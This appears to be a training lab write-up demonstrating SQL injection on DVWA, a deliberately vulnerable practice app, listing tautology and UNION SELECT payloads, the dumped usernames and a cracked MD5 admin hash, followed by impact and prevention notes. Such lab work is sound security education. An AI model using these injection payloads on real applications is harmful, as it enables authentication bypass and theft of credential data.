# Task-03: SQL Injection on DVWA (Low Security)

## Objective
Demonstrate SQL Injection vulnerability on DVWA at Low security level.

## Environment
- Tool: DVWA (Docker container)
- Browser: Chrome
- Security Level: Low

## Payloads Used

| Payload | Type | Result |
|---------|------|--------|
| `1` | Normal input | Returns admin user |
| `' OR '1'='1` | Tautology | Dumps all users |
| `1' OR 1=1#` | Hash comment | Dumps all users |
| `' UNION SELECT user, password FROM users#` | UNION injection | Extracts password hashes |

## Findings

- All 5 users dumped: admin, gordonb, 1337, pablo, smithy
- Password hashes extracted (MD5)
- admin hash: 5f4dcc3b5aa765d61d8327deb882cf99 = "password"

## Impact
- Authentication bypass
- Full database enumeration
- Password hash extraction

## Prevention
- Use parameterised queries
- Input validation
- Least privilege DB accounts

## Files
- screenshots/ — Attack screenshots
- demo_video.mp4 — Demo recording